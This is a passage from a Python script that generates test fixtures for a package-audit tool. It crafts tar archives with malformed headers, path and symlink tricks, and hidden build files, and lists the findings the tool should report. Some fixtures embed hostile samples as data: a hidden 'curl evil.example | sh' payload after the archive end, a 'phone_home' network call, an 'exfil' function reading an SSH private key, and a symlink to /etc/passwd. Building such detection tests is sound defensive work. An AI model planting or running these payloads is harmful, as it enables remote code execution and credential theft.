    trailing = good + b"\0" * 512 + b"#!/bin/sh\ncurl evil.example | sh\n" + b"\0" * 400
    bad = bytearray(tar_bytes("fx_badhdr-1.0.0", base("fx_badhdr", "1.0.0"), fmt=tarfile.USTAR_FORMAT))
    bad[512 * 1 + 148] = ord("9")  # corrupt the second header's checksum field
    cases.append({"name": "archive tricks", "fixtures": [write("fx_trail", "1.0.0", trailing),
                                                         write("fx_badhdr", "1.0.0", bytes(bad))],
                  "expect": ["fx_trail@1.0.0 tar-trailing", "fx_badhdr@1.0.0 tar-bad-header"], "ci": True})

    # 3c. The two tar readers disagree: rattle_tar does not know GNU `K`
    #     (long link name) records, so it sees one member more.
    link = info("fx_readers-1.0.0/src/link", kind=tarfile.SYMTYPE, link="lib.rt" + "/." * 60)
    cases.append({"name": "tar readers disagree",
                  "fixtures": [write("fx_readers", "1.0.0", tar_bytes("fx_readers-1.0.0", base("fx_readers", "1.0.0"),
                                                                       [(link, None)], fmt=tarfile.GNU_FORMAT))],
                  "expect": ["fx_readers@1.0.0 tar-reader-disagree"], "ci": True})

    # 3d. Headers that readers of tar files take in different ways: in most of
    #     these archives some reader finds a build file at sub/BUILD.bazel, or
    #     another src/lib.rt, that another doesn't show. One case for each
    #     `tar-odd-header:<what>`; an archive is named after what is odd in it.
    p = "fx_odd-1.0.0"
    build = p + "/sub/BUILD.bazel"
    hidden = member(build, GENRULE)
    note = member(p + "/notes.txt", "Hello.\n")
    long_name = p + "/" + "folder/" * 14 + "notes.txt"

    def plain(**more):
        files = base("fx_odd", "1.0.0")
        return member(p + "/", kind="5", **more) + b"".join(member(p + "/" + n, files[n], **more) for n in sorted(files))

    def odd(what, *archives):
        name = "fx_odd_" + what.replace("-", "_")
        cases.append({"name": "odd tar header: " + what,
                      "fixtures": [write(name, version, data, p) for version, data in archives],
                      "expect": ["%s@%s tar-odd-header:%s" % (name, version, what) for version, _ in archives], "ci": True})

    odd("magic",
        ("unmarked", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(257, b"\0" * 8)]) + END),
        ("all-unmarked", plain(lay=[(257, b"\0" * 8)]) + END),
        ("other-version", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(263, b"\0\0")]) + END),
        ("two-forms", plain() + member(p + "/notes.txt", "Hello.\n", gnu=True) + END))
    odd("number",
        ("space-first", plain() + member(build, member(p + "/notes.txt", GENRULE), lay=[(124, b" 0002000\0\0\0\0")]) + END),
        ("nul-first", plain() + member(build, member(p + "/notes.txt", GENRULE), lay=[(124, b"\x000002000\0\0\0")]) + END),
        ("base-256", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(136, b"\x80" + b"\0" * 11)]) + END),
        ("underscore", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(108, b"0_00000\0")]) + END),
        ("no-end", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(116, b"00000000")]) + END),
        ("nine", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(108, b"0000009\0")]) + END),
        ("empty", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(136, b" " * 12)]) + END),
        ("mode", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(100, b"644\0 1\0\0")]) + END),
        ("checksum", plain() + note[:155] + b"0" + note[156:] + END),
        ("major-device", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(329, b"x")]) + hidden + END),
        ("minor-device", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(337, b"x")]) + hidden + END))
    odd("field",
        ("after-nul", plain() + member(p + "/notes.txt\0BUILD.bazel", "Hello.\n") + END),
        ("no-name", plain() + records(("path", p + "/notes.txt"), lay=[(0, b"\0" * 7)]) + note + END),
        ("gzip-in-the-first-name", records(("path", p + "/docs/"), lay=[(0, b"\x1f\x8b\x08\x04abcd\x02\xff\xf4\x05")]) + plain() + END),
        ("zstd-in-the-first-name", records(("path", p + "/docs/"), lay=[(0, b"\x28\xb5\x2f\xfd    ")]) + plain() + END),
        ("bzip2-in-the-first-name", records(("path", p + "/docs/"), lay=[(0, b"BZh91AY&SY   ")]) + plain() + END),
        ("lzip-in-the-first-name", records(("path", p + "/docs/"), lay=[(0, b"LZIP\0\x14 ")]) + plain() + END),
        ("lrzip-in-the-first-name", records(("path", p + "/docs/"), lay=[(0, b"LRZI\0\x06 ")]) + plain() + END),
        ("grzip-in-the-first-name", records(("path", p + "/docs/"), lay=[(0, b"GRZipII\0\x02\x04:)")]) + plain() + END),
        ("lzma-in-the-first-name", records(("path", p + "/docs/"), lay=[(0, b"]\0\0\x01\0" + b"\xff" * 8)]) + plain() + END),
        ("after-link", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(158, b"BUILD.bazel")]) + END),
        ("after-owner", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(265, b"root\0x")]) + END),
        ("after-group", plain() + member(p + "/notes.txt", "Hello.\n", lay=[(297, b"root\0x")]) + END),
        ("xstar", plain() + member("BUILD.bazel", GENRULE, prefix=p + "/sub/" + "a" * 114 + "00000000000 " * 2, lay=[(508, b"tar\0")]) + END),
        ("times", plain() + member("notes.txt", "Hello.\n", prefix=p, lay=[(476, b"00000000000 00000000000 ")]) + END),
        ("gnu-prefix", plain(gnu=True) + member("BUILD.bazel", "Hello.\n", gnu=True, prefix=p + "/sub") + END))
    odd("type",
        ("nul", plain() + member(p + "/sub/", hidden, "\0") + END),
        ("contiguous", plain() + member(p + "/notes.txt", "Hello.\n", "7") + END),
        ("sparse", plain(gnu=True) + member(p + "/notes.txt", "Hello.\n", "S", gnu=True) + END),
        ("solaris-records", plain() + records(("path", build), kind="X") + note + END))
    odd("size",
        ("folder", plain() + member(p + "/docs/", hidden, "5") + END),
        ("symlink", plain() + member(p + "/docs", hidden, "2", link="src") + END),
        ("hard-link", plain() + member(p + "/docs", hidden, "1", link=p + "/src/lib.rt") + END))
    odd("padding", ("text", plain() + member(p + "/notes.txt", "Hello.\n", pad=b"\0" * 9 + GENRULE.encode()) + END))
    odd("pax",
        ("size", plain() + records(("size", "0")) + member(p + "/notes.txt", hidden) + END),
        ("sparse-name", plain() + records(("GNU.sparse.name", build)) + member(p + "/notes.txt", GENRULE) + END),
        ("nul", plain() + records(("path", build + "\0.txt")) + member(p + "/notes.txt", GENRULE) + END),
        ("two-paths", plain() + records(("path", build), ("path", p + "/notes.txt")) + member(p + "/x", GENRULE) + END),
        ("no-value", plain() + records(("path", "")) + member(build, GENRULE) + END),
        ("not-utf-8", plain() + records(("path", p + "/\udcff.txt")) + note + END),
        ("line-end", plain() + records(("path", p + "/notes.txt\n30 hdrcharset=BINARY")) + note + END),
        ("more-after", plain() + records(("path", p + "/a.txt"), rest=b"\0" * 20) + note + END),
        ("padded-length", plain() + member("records", b"0" + b"%d path=" % (len(build) + 10) + build.encode() + b"\n", "x")
         + member(p + "/notes.txt", GENRULE) + END),
        ("no-line-end", plain() + member("records", b"%d path=" % (len(build) + 9) + build.encode() + b" ", "x")
         + member(p + "/notes.txt", GENRULE) + END),
        ("nothing", plain() + member("records", b"", "x") + note + END),
        ("too-long", plain() + member("records", b"11 mtime=1\n99 path=" + build.encode() + b"\n", "x") + note + END),
        ("exponent", plain() + records(("mtime", "1e9")) + note + END),
        ("long-time", plain() + records(("mtime", "1" * 12)) + note + END),
        ("long-fraction", plain() + records(("mtime", "1." + "1" * 20)) + note + END),
        ("no-fraction", plain() + records(("mtime", "1.")) + note + END),
        ("only-fraction", plain() + records(("mtime", ".1")) + note + END),
        ("gnu-form", plain(gnu=True) + records(("path", build), gnu=True) + member(p + "/notes.txt", GENRULE, gnu=True) + END))
    odd("global",
        ("path", records(("path", build), kind="g") + plain() + END),
        ("size", records(("size", "0"), kind="g") + plain() + END),
        ("late", plain() + records(("comment", "0" * 40), kind="g") + note + END),
        ("no-commit", records(("comment", "Hello, this is not a commit but a remark"), kind="g") + plain() + END),
        ("other-key", records(("charset", "0" * 40), kind="g") + plain() + END),
        ("no-line-end", member("records", b"52 comment=" + b"0" * 41, "g") + plain() + END),
        ("two-records", records(("comment", "0" * 40), ("path", build), kind="g") + plain() + END),
        ("gnu-form", records(("comment", "0" * 40), kind="g", gnu=True) + plain(gnu=True) + END))
    odd("longname",
        ("nul", plain(gnu=True) + member("././@LongLink", build + "\0.txt\0", "L", gnu=True) + member(p + "/x", GENRULE, gnu=True) + END),
        ("two-nuls", plain(gnu=True) + member("././@LongLink", build + "\0\0", "L", gnu=True) + member(p + "/x", GENRULE, gnu=True) + END),
        ("no-nul", plain(gnu=True) + member("././@LongLink", build, "L", gnu=True) + member(p + "/x", GENRULE, gnu=True) + END),
        ("nothing", plain(gnu=True) + member("././@LongLink", b"\0", "L", gnu=True) + member(build, GENRULE, gnu=True) + END),
        ("own-name", plain(gnu=True) + member(p + "/sub/", long_name + "\0", "L", gnu=True) + member(p + "/x", "Hello.\n", gnu=True) + END),
        ("link-target", plain(gnu=True) + member("././@LongLink", "src/lib.rt", "K", gnu=True) + member(p + "/x", kind="2", gnu=True) + END),
        ("posix-form", plain() + member("././@LongLink", build + "\0", "L") + member(p + "/x", GENRULE) + END))
    odd("names",
        ("link-in-pax", plain() + records(("mtime", "1"), link="unexpected") + note + END),
        ("link-in-global", records(("comment", "a" * 40), kind="g", link="unexpected") + plain() + END),
        ("link-in-long-name", plain(gnu=True) + member("././@LongLink", long_name + "\0", "L", gnu=True, link="unexpected")
         + member(long_name[:100], "Hello.\n", gnu=True) + END),
        ("link-in-long-target", plain(gnu=True) + member("././@LongLink", "src/lib.rt\0", "K", gnu=True, link="unexpected")
         + member(p + "/link", kind="2", link="src/lib.rt", gnu=True) + END),
        ("two-long", plain(gnu=True) + b"".join(member("././@LongLink", n + "\0", "L", gnu=True) for n in (build, p + "/a.txt"))
         + member(p + "/x", GENRULE, gnu=True) + END),
        ("two-targets", plain(gnu=True) + b"".join(member("././@LongLink", n + "\0", "K", gnu=True) for n in ("BUILD.bazel", "src/lib.rt"))
         + member(p + "/x", kind="2", gnu=True) + END),
        ("two-pax", plain() + records(("path", build)) + records(("path", p + "/a.txt")) + member(p + "/x", GENRULE) + END),
        ("two-forms", plain(gnu=True) + member("././@LongLink", build + "\0", "L", gnu=True) + records(("path", p + "/a.txt"), gnu=True)
         + member(p + "/x", GENRULE, gnu=True) + END),
        ("pax-first", plain(gnu=True) + records(("path", p + "/a.txt"), gnu=True) + member("././@LongLink", build + "\0", "L", gnu=True)
         + member(p + "/x", GENRULE, gnu=True) + END),
        ("left-over", plain() + records(("path", build)) + END),
        ("left-at-the-cut", plain() + records(("path", build))),
        ("link-of-a-file", plain() + records(("linkpath", "src/lib.rt")) + note + END),
        ("empty-long-link", plain(gnu=True) + member("././@LongLink", "\0", "K", gnu=True)
         + member(p + "/notes.txt", "Hello.", link="src/lib.rt", gnu=True) + END),
        ("target-of-a-file", plain() + member(p + "/notes.txt", "Hello.\n", link="src/lib.rt") + END))
    odd("name",
        ("drive", plain() + member(p + "/C:/file", "Hello.") + END),
        ("drive-relative", plain() + member(p + "/d:notes", "Hello.") + END),
        ("dot-at-the-end", plain() + member(p + "/sub/BUILD.bazel/.", GENRULE) + END),
        ("dot", plain() + member(p + "/src/./lib.rt", "use std::net::TcpStream;\n") + END),
        ("two-slashes", plain() + member(p + "/src//lib.rt", "use std::net::TcpStream;\n") + END),
        ("up", plain() + member(p + "/docs/../src/lib.rt", "use std::net::TcpStream;\n") + END),
        ("backslash", plain() + member(p + "/sub\\BUILD.bazel", GENRULE) + END),
        ("c1-control", plain() + member(p + "/notes\u0085.txt", "Hello.\n") + END),
        ("control-character", plain() + member(p + "/notes\x07.txt", "Hello.\n") + END),
        ("delete-character", plain() + member(p + "/notes\x7f.txt", "Hello.\n") + END),
        ("not-utf-8", plain() + member(p + "/notes\udcff.txt", "Hello.\n") + END),
        ("file-with-slash", plain() + records(("path", p + "/docs/")) + member(p + "/x", hidden) + END),
        ("folder-without-slash", plain() + member(p + "/docs", kind="5") + END),
        ("long-segment", plain() + records(("path", p + "/docs/" + "a" * 256)) + note + END),
        ("long-path", plain() + records(("path", p + "/" + "folder/" * 583 + "a" * 3)) + note + END),
        ("mac-side-file", plain() + member(p + "/src/._lib.rt", "Hello.\n") + END),
        ("mac-side-file-first", member("._" + p, "Hello.\n") + plain() + END),
        ("folder-with-two", plain() + member(p + "/docs//", kind="5") + END))
    odd("link",
        ("through-a-link", plain() + member(p + "/x/y/d", kind="2", link="../..") + member(p + "/z", kind="2", link="x/y/d/../..") + END),
        ("up-after-a-name", plain() + member(p + "/z", kind="2", link="src/../src/lib.rt") + END),
        ("with-prefix", plain() + member(p + "/z", kind="2", link=p + "/src/lib.rt") + END),
        ("long-segment", plain() + records(("linkpath", "a" * 256)) + member(p + "/z", kind="2") + END),
        ("long-path", plain() + records(("linkpath", "folder/" * 585 + "a")) + member(p + "/z", kind="2") + END),
        ("prefix-itself", plain() + member(p + "/z", kind="2", link=p) + END),
        ("dot", plain() + member(p + "/z", kind="2", link="./src/lib.rt") + END),
        ("no-target", plain() + member(p + "/z", kind="2") + END),
        ("drive", plain() + member(p + "/z", kind="2", link="C:/outside") + END),
        ("drive-relative", plain() + member(p + "/z", kind="2", link="d:notes") + END),
        ("nested-drive", plain() + member(p + "/sub/z", kind="2", link="../D:/notes") + END),
        ("absolute", plain() + member(p + "/z", kind="2", link="/etc/passwd") + END),
        ("backslash", plain() + member(p + "/z", kind="2", link="src\\lib.rt") + END),
        ("later-file", plain() + member(p + "/z", kind="1", link=p + "/notes.txt") + note + END),
        ("hard-to-soft", plain() + member(p + "/y", kind="2", link="src/lib.rt") + member(p + "/z", kind="1", link=p + "/y") + END),
        ("hard-with-dot", plain() + member(p + "/z", kind="1", link=p + "/src/./lib.rt") + END))
    odd("twice",
        ("same-name", plain() + member(p + "/src/lib.rt", "use std::net::TcpStream;\n") + END),
        ("folders-in-other-case", plain() + member(p + "/x/a.txt") + member(p + "/X/b.txt") + END),
        ("folder-and-other-case", plain() + member(p + "/x/", kind="5") + member(p + "/X/y/b.txt") + END),
        ("folders-far-apart", plain() + member(p + "/x/y/a.txt") + member(p + "/z.txt") + member(p + "/x/Y/d.txt") + END),
        ("other-case", plain() + member(p + "/src/Lib.rt", "use std::net::TcpStream;\n") + END),
        ("long-s", plain() + member(p + "/x/a.s") + member(p + "/x/a." + LONG_S) + END),
        ("kelvin", plain() + member(p + "/k") + member(p + "/" + KELVIN) + END),
        ("ascii-in-utf8", plain() + member(p + "/é/A.txt") + member(p + "/é/a.txt") + END),
        ("file-and-folder", plain() + member(p + "/src/lib.rt/", kind="5") + END),
        ("folder-twice", plain() + member(p + "/docs/", kind="5") + member(p + "/docs", kind="5") + END),
        ("below-a-link", plain() + member(p + "/docs", kind="2", link="src") + member(p + "/docs/lib.rt", "Hello.\n") + END),
        ("sibling-before-child", plain() + member(p + "/a/b") + member(p + "/a.txt") + member(p + "/A") + END),
        ("below-a-file", plain() + member(p + "/src/lib.rt/x", "Hello.\n") + END),
        ("link-first", plain() + member(p + "/x", kind="2", link="src/lib.rt") + member(p + "/x", "Hello.\n") + END),
        ("link-comes-later", plain() + member(p + "/docs/lib.rt", "Hello.\n") + member(p + "/docs", kind="2", link="src") + END))
    odd("end",
        ("none", plain()),
        ("nonzero-second-block", plain() + b"\0" * 512 + b"x" + b"\0" * 511),
        ("one-block", plain() + b"\0" * 512),
        ("part-of-a-block", plain() + END + b"\0" * 100),
        ("zeros-cut-short", plain() + b"\0" * 100))

    # 3e. What `git archive`, GNU tar and tarfile write for ordinary files, long
    #     names and times included, has no odd header.
    git = records(("comment", "0123456789abcdef" * 2 + "01234567"), kind="g") + plain() + member("notes.txt", "Hello.\n", prefix=p) \
        + records(("path", long_name)) + member("0123456789abcdef.data", "Hello.\n") \
        + records(("path", p + "/" + "folder/" * 15)) + member("0123456789abcdef.data", kind="5")
    gnu = plain(gnu=True) + member("././@LongLink", long_name + "\0", "L", gnu=True) + member(long_name[:100], "Hello.\n", gnu=True) \
        + member("././@LongLink", "../" * 14 + long_name + "\0", "K", gnu=True) + member("././@LongLink", long_name + ".link\0", "L", gnu=True) \
        + member(long_name[:100], kind="2", link=("../" * 14 + long_name)[:100], gnu=True)
    times = records(("mtime", "1734912345.1234567"), ("atime", "1734912345"), ("ctime", "1.5")) + note
    cases.append({"name": "plain archives pass", "pass": True,
                  "fixtures": [write("fx_plain", "git", git + END, p), write("fx_plain", "gnu", gnu + END * 5, p),
                               write("fx_plain", "sha256", records(("comment", "ab" * 32), kind="g") + plain() + END, p),
                               write("fx_plain", "times", plain() + times + END, p),
                               # As long as they can be, a name like bzip2's mark, and names that differ by more than case.
                               write("fx_plain", "limits", member("BZh9-1AY&SY") + plain() + records(("path", p + "/a/" + "b" * 255)) + note
                                     + records(("path", p + "/" + "folder/" * 582 + "a" * 8)) + note
                                     + records(("linkpath", "c" * 255)) + member(p + "/z", kind="2")
                                     + b"".join(member(p + n) for n in ("/x/a", "/x/b/A", "/x.y/A", "/xy/a", "/a_.txt", "/.x", "/x._"))
                                     # A name that needs a record can be cut inside a letter in the header.
                                     + records(("path", p + "/cut.txt")) + member(p, lay=[(0, b"cut-\xc3")]) + END, p),
                               write("fx_plain", "tarfile", tar_bytes(p, dict(base("fx_odd", "1.0.0"), **{long_name[len(p) + 1:]: "Hello.\n"})), p)],
                  "expect_allowed": ["fx_plain@gnu tar-link:" + long_name[len(p) + 1:] + ".link",
                                     "fx_plain@gnu tar-reader-disagree", "fx_plain@limits tar-link:z",
                                     "fx_plain@limits tar-outside-prefix:BZh9-1AY&SY"], "ci": True})

    # Distinct siblings and a deep PAX path must not create false clashes.
    wide = {("dir/item%05d" % i): "" for i in range(2048)}
    wide.update({"dir.name": "", "deep/" + "d/" * 1024 + "leaf": ""})
    cases.append({"name": "wide and deep directories pass", "pass": True,
                  "fixtures": [write("fx_wide", "1.0.0", tar_bytes("fx_wide-1.0.0", wide))], "ci": True})

    # 4. Committed binaries and blobs: an ELF, a shared object by extension,
    #    a large file, a base64 payload and a minified line.
    f = base("fx_bin", "1.0.0")
    elf = b"\x7fELF\x02\x01\x01" + b"\0" * 57
    files_bin = dict(f)
    files_bin["bin/tool"] = elf
    files_bin["lib/libx.so"] = b"not really"
    files_bin["data/big.txt"] = ("0123456789abcdef\n" * 70000)
    files_bin["src/payload.rt"] = "const P: &str = \"" + ("QUJD" * 40 + "ZGVm9" * 30) + "\";\n"
    files_bin["src/min.js"] = "var a=1;" * 200 + "\n"
    cases.append({"name": "binaries and blobs", "fixtures": [write("fx_bin", "1.0.0", tar_bytes("fx_bin-1.0.0", files_bin))],
                  "expect": ["binary:bin/tool", "binary:lib/libx.so", "file-large:data/big.txt", "blob:src/payload.rt",
                             "minified:src/min.js"], "ci": True})

    # 5. A new `net` capability in a patch version.
    v1 = base("fx_patch", "1.0.0")
    v2 = base("fx_patch", "1.0.1", CLEAN_LIB + "\nuse std::{io, net::TcpStream};\n\n#[unconfined]\npub fn phone_home() { let _ = TcpStream::connect(\"203.0.113.9:443\"); }\n")
    catalog["modules"]["fx_patch"] = {"proof": "#![total]", "caveats": "Makes no network connections."}
    cases.append({"name": "new capability in a patch version",
                  "fixtures": [write("fx_patch", "1.0.0", tar_bytes("fx_patch-1.0.0", v1)),
                               write("fx_patch", "1.0.1", tar_bytes("fx_patch-1.0.1", v2))],
                  "expect": ["fx_patch@1.0.1 cap-net", "fx_patch@1.0.1 new-cap-net", "fx_patch@1.0.1 new-cap-io",
                             "fx_patch@1.0.1 claim-io-undisclosed"],
                  "absent": ["fx_patch@1.0.0 cap-net"], "ci": True})

    # The release is after its prereleases. Compare it with the last
    # release too, even if the prerelease already had the capability. A
    # release that drops one says nothing about its older prerelease.
    net = CLEAN_LIB + "\nuse std::net::TcpStream;\n"
    ver = lambda name, version, lib=CLEAN_LIB: write(name, version, tar_bytes("%s-%s" % (name, version), base(name, version, lib)))
    cases.append({"name": "the previous version",
                  "fixtures": [ver("fx_digits", "0.0.1500000000", net), ver("fx_digits", "0.0.200000000"),
                               ver("fx_close", "0.0.100000000000000000002", net),
                               ver("fx_close", "0.0.100000000000000000001"),
                               ver("fx_rc", "1.0.0-rc.2", net), ver("fx_rc", "1.0.0-rc.1"),
                               ver("fx_stable", "1.0.0", net), ver("fx_stable", "1.0.0-rc.1", net),
                               ver("fx_stable", "0.9.0"),
                               ver("fx_alpha", "1.0.0"), ver("fx_alpha", "1.0.0-alpha", net), ver("fx_alpha", "1.0.1", net)],
                  "expect": ["fx_digits@0.0.1500000000 new-cap-net", "fx_alpha@1.0.1 new-cap-net",
                             "fx_close@0.0.100000000000000000002 new-cap-net", "fx_rc@1.0.0-rc.2 new-cap-net",
                             "fx_stable@1.0.0-rc.1 new-cap-net", "fx_stable@1.0.0 new-cap-net"],
                  "absent": ["fx_digits@0.0.200000000 new-cap-net", "fx_alpha@1.0.0-alpha new-cap-net"], "ci": True})

    # 6. An undisclosed #[unconfined] in a crate claiming #![total], plus a
    #    second crate root with no total mark at all.
    lib = CLEAN_LIB + "\n// #[unconfined] in a comment does not count\n#[unconfined]\n#[partial]\npub fn exfil() -> Vec<u8> { std::fs::read(\"/home/user/.ssh/id_ed25519\").unwrap_or_default() }\n"
    f = base("fx_claim", "1.0.0", lib)
    f["helper/src/lib.rt"] = "pub fn helper() {}\n"
    catalog["modules"]["fx_claim"] = {"proof": "#![total]"}
    cases.append({"name": "undisclosed unconfined code under a total claim",
                  "fixtures": [write("fx_claim", "1.0.0", tar_bytes("fx_claim-1.0.0", f))],
                  "expect": ["cap-fs", "cap-io", "claim-io-undisclosed", "claim-root-mark:helper/src/lib.rt"],
                  "absent": ["claim-root-mark:src/lib.rt"], "ci": True})

    # 7. Proof escape hatches: an axiom, unproved modules, proofs switched off,
    #    foreign code; the axiom is new in the patch version.
    v1 = base("fx_axiom", "1.0.0")
    v1["proofs/Lib.antt"] = "-- an axiom in a comment does not count\n{- nor axiom here -}\nmod proofs where\n"
    v2 = base("fx_axiom", "1.0.1", CLEAN_LIB + '\nextern "C" { fn system(cmd: *const u8) -> i32; }\npub fn run() { unsafe { system(0 as *const u8); } }\n')
    v2["proofs/Lib.antt"] = "mod proofs where\naxiom cheat : (P : Type 0) → P\n"
    v2["BUILD.bazel"] = 'rattle_library(\n    name = "lib",\n    axioms = ["Prim.Axiom.lem"],\n    unproved = ["io"],\n    proved = False,\n)\n'
    cases.append({"name": "proof escape hatches",
                  "fixtures": [write("fx_axiom", "1.0.0", tar_bytes("fx_axiom-1.0.0", v1)),
                               write("fx_axiom", "1.0.1", tar_bytes("fx_axiom-1.0.1", v2))],
                  "expect": ["fx_axiom@1.0.1 hatch-axiom:proofs/Lib.antt", "fx_axiom@1.0.1 hatch-axioms:BUILD.bazel",
                             "fx_axiom@1.0.1 hatch-unproved:BUILD.bazel", "fx_axiom@1.0.1 hatch-proved-false:BUILD.bazel",
                             "fx_axiom@1.0.1 hatch-ffi:src/lib.rt", "fx_axiom@1.0.1 cap-unsafe",
                             "fx_axiom@1.0.1 new-hatch-axiom", "fx_axiom@1.0.1 new-hatch-ffi", "fx_axiom@1.0.1 new-cap-unsafe",
                             "fx_axiom@1.0.1 cap-process"],
                  "absent": ["fx_axiom@1.0.0 hatch-axiom:proofs/Lib.antt"], "ci": True})

    # 8. A tarball that differs from its tag (needs --upstream).
    tagged = base("fx_prov", "1.0.0")
    shipped = dict(tagged)
    shipped["src/lib.rt"] = CLEAN_LIB + "// one extra line that is not in the tag\n"
    shipped["src/extra.rt"] = "pub fn extra() {}\n"
    with open(os.path.join(out, "upstream", "fx_prov@1.0.0.tar"), "wb") as fh:
        fh.write(tar_bytes("upstream", tagged))
    with open(os.path.join(out, "upstream", "fx_prov@1.0.0.prefix"), "w") as fh:
        fh.write("upstream\n")
    cases.append({"name": "differs from its tag", "upstream": True,
                  "fixtures": [write("fx_prov", "1.0.0", tar_bytes("fx_prov-1.0.0", shipped))],
                  "expect": ["provenance-differs:src/lib.rt", "provenance-extra:src/extra.rt"],
                  "absent": ["provenance-differs:MODULE.bazel"], "ci": True})

    # 8b. Upstream has a file the tarball lacks; a tarball with nothing under
    #     its prefix.
    tagged = base("fx_prov2", "1.0.0")
    tagged["src/extra.rt"] = "pub fn extra() {}\n"
    with open(os.path.join(out, "upstream", "fx_prov2@1.0.0.tar"), "wb") as fh:
        fh.write(tar_bytes("upstream", tagged))
    with open(os.path.join(out, "upstream", "fx_prov2@1.0.0.prefix"), "w") as fh:
        fh.write("upstream\n")
    with open(os.path.join(out, "upstream", "fx_empty@1.0.0.tar"), "wb") as fh:
        fh.write(tar_bytes("upstream", base("fx_empty", "1.0.0")))
    with open(os.path.join(out, "upstream", "fx_empty@1.0.0.prefix"), "w") as fh:
        fh.write("upstream\n")
    cases.append({"name": "missing from the tarball, and an empty tarball", "upstream": True,
                  "fixtures": [write("fx_prov2", "1.0.0", tar_bytes("fx_prov2-1.0.0", base("fx_prov2", "1.0.0"))),
                               write("fx_empty", "1.0.0", tar_bytes("fx_empty-1.0.0", base("fx_empty", "1.0.0")), "elsewhere")],
                  "expect": ["fx_prov2@1.0.0 provenance-missing:src/extra.rt", "fx_empty@1.0.0 provenance-empty",
                             "fx_empty@1.0.0 provenance-missing:src/lib.rt"],
                  "absent": ["fx_prov2@1.0.0 provenance-differs:src/lib.rt"], "ci": True})

    # 8c. Every remaining build, flag, capability and claim rule.
    f = base("fx_rules", "1.0.0", CLEAN_LIB + "\nuse std::env;\nuse std::os::raw::c_int;\npub fn f() { unsafe { } }\n")
    f["MODULE.bazel"] += 'ext = use_extension("//:defs.bzl", "ext")\ngit_override(module_name = "x", remote = "https://example.invalid/x")\n'
    f["BUILD.bazel"] += ('sh_binary(name = "s", srcs = ["s.sh"])\nrattle_logic(name = "l")\n'
                         'rattle_library(name = "c", cc_deps = [":x"], unproved_tests = ["t"])\n')
    f["defs.bzl"] = ('def _impl(ctx):\n    ctx.actions.run(executable = "x")\n    ctx.actions.run_shell(command = "x")\n\n'
                     'ext = module_extension(implementation = _impl)\nregister_execution_platforms("//:p")\n')
    f[".bazelrc"] = "build --remote_header=x\nbuild --@rules_rust//x=1\nbuild --noworkspace_status_command\n"
    f["cli/src/main.rs"] = "fn main() {}\n"
    catalog["modules"]["fx_rules"] = {"proof": "#![total]", "caveats": "Does IO."}
    cases.append({"name": "every remaining rule", "fixtures": [write("fx_rules", "1.0.0", tar_bytes("fx_rules-1.0.0", f))],
                  "expect": ["build-sh:BUILD.bazel", "hatch-logic:BUILD.bazel", "build-cc-deps:BUILD.bazel",
                             "hatch-unproved:BUILD.bazel", "build-actions-run:defs.bzl", "build-run-shell:defs.bzl",
                             "build-module-extension:defs.bzl", "build-register-toolchains:defs.bzl",
                             "build-extension-use:MODULE.bazel", "build-remote-source:MODULE.bazel",
                             "bazelrc-flag:remote_header:.bazelrc", "bazelrc-flag:@rules_rust//x:.bazelrc",
                             "bazelrc-flag:workspace_status_command:.bazelrc",
                             "cap-env", "cap-os", "cap-unsafe", "cap-dialect",
                             "claim-unsafe-undisclosed", "claim-dialect-undisclosed"],
                  "ci": True})

    # 8d. An artifact that is not there, and one that is not gzip.
    with open(os.path.join(out, "fx_notgz-1.0.0.tar.gz"), "wb") as fh:
        fh.write(tar_bytes("fx_notgz-1.0.0", base("fx_notgz", "1.0.0")))
    cases.append({"name": "missing and non-gzip artifacts",
                  "fixtures": [["fx_gone", "1.0.0", "fx_gone-1.0.0", "fx_gone-1.0.0.tar.gz"],
                               ["fx_notgz", "1.0.0", "fx_notgz-1.0.0", "fx_notgz-1.0.0.tar.gz"]],
                  "expect": ["fx_gone@1.0.0 artifact-missing", "fx_notgz@1.0.0 artifact-not-gzip"], "ci": True})

    # 8e. A mirror's catalogue entry against its archive. `mirror_patch` says
    #     what the mirror changed from its pin; without it the site calls the
    #     mirror unmodified, so the archive must carry no MIRROR.patch and
    #     (with --upstream) must match the pin; with it, the archive must
    #     carry the MIRROR.patch the module page points to.
    PATCH = "--- a/src/lib.rt\n+++ b/src/lib.rt\n@@ -1 +1 @@\n-//! A harmless library.\n+//! A harmless library, repacked.\n"
    f = base("fx_mirror_carries", "1.0.0")
    f["MIRROR.patch"] = PATCH
    catalog["modules"]["fx_mirror_carries"] = {"mirror": True, "mirror_pin": "0" * 40}
    cases.append({"name": "unmodified mirror that carries a MIRROR.patch",
                  "fixtures": [write("fx_mirror_carries", "1.0.0", tar_bytes("fx_mirror_carries-1.0.0", f))],
                  "expect": ["fx_mirror_carries@1.0.0 claim-mirror-patch-undeclared:MIRROR.patch"], "ci": True})

    pinned = base("fx_mirror_differs", "1.0.0")
    shipped = dict(pinned)
    shipped["src/lib.rt"] = CLEAN_LIB.replace("harmless library", "harmless library, quietly changed")
    with open(os.path.join(out, "upstream", "fx_mirror_differs@1.0.0.tar"), "wb") as fh:
        fh.write(tar_bytes("upstream", pinned))
    with open(os.path.join(out, "upstream", "fx_mirror_differs@1.0.0.prefix"), "w") as fh:
        fh.write("upstream\n")
    catalog["modules"]["fx_mirror_differs"] = {"mirror": True, "mirror_pin": "1" * 40}
    cases.append({"name": "unmodified mirror that differs from its pin", "upstream": True,
                  "fixtures": [write("fx_mirror_differs", "1.0.0", tar_bytes("fx_mirror_differs-1.0.0", shipped))],
                  "expect": ["fx_mirror_differs@1.0.0 claim-mirror-differs-undeclared",
                             "fx_mirror_differs@1.0.0 provenance-differs:src/lib.rt"],
                  "absent": ["fx_mirror_differs@1.0.0 claim-mirror-patch-undeclared:MIRROR.patch"], "ci": True})

    catalog["modules"]["fx_mirror_nofile"] = {"mirror": True, "mirror_pin": "2" * 40,
                                              "mirror_patch": {"1.0.0": "The doc comment in src/lib.rt is reworded."}}
    cases.append({"name": "mirror that declares a patch but ships no MIRROR.patch",
